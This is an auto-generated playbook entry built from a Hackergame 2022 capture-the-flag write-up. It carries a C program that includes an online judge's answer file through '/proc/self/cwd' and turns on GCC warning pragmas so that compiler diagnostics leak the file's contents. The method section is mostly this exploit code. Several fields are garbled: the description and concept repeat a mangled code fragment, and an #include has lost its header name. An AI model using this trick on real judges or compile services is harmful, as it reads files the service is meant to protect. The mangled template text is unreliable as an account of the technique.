# q1 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0DFC68BE61A882A`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/GalaxySnail/src/q10_安全的在线测评/q1-3.c
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/GalaxySnail/src/q10_安全的在线测评/q1-3.c
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  pragma GCC diagnostic warning "-Wall" pragma GCC diagnostic warning "-Wextra" #include "/proc/self/cwd/data/static.out"

## Concept

include  pragma GCC diagnostic warning "-Wall" pragma GCC diagnostic warning "-Wextra" #include "/proc/self/cwd/data/static.out"

## Objective

Use the documented q1 3 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- q1 3
- miscellaneous

## Phases

### analysis: Review the documented script

include  pragma GCC diagnostic warning "-Wall" pragma GCC diagnostic warning "-Wextra" #include "/proc/self/cwd/data/static.out"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: q1 3

Run the documented q1 3 script with challenge-specific values.

```c
#include 

// 经过搜索，可以用 pragma 指令开启警告
// 这样一份代码就能获得两行输出
// https://gcc.gnu.org/onlinedocs/gcc/Diagnostic-Pragmas.html
#pragma GCC diagnostic warning "-Wall"
#pragma GCC diagnostic warning "-Wextra"

int main(void)
{
    #include "/proc/self/cwd/data/static.out"
    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/GalaxySnail/src/q10_安全的在线测评/q1-3.c`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/GalaxySnail/src/q10_安全的在线测评/q1-3.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
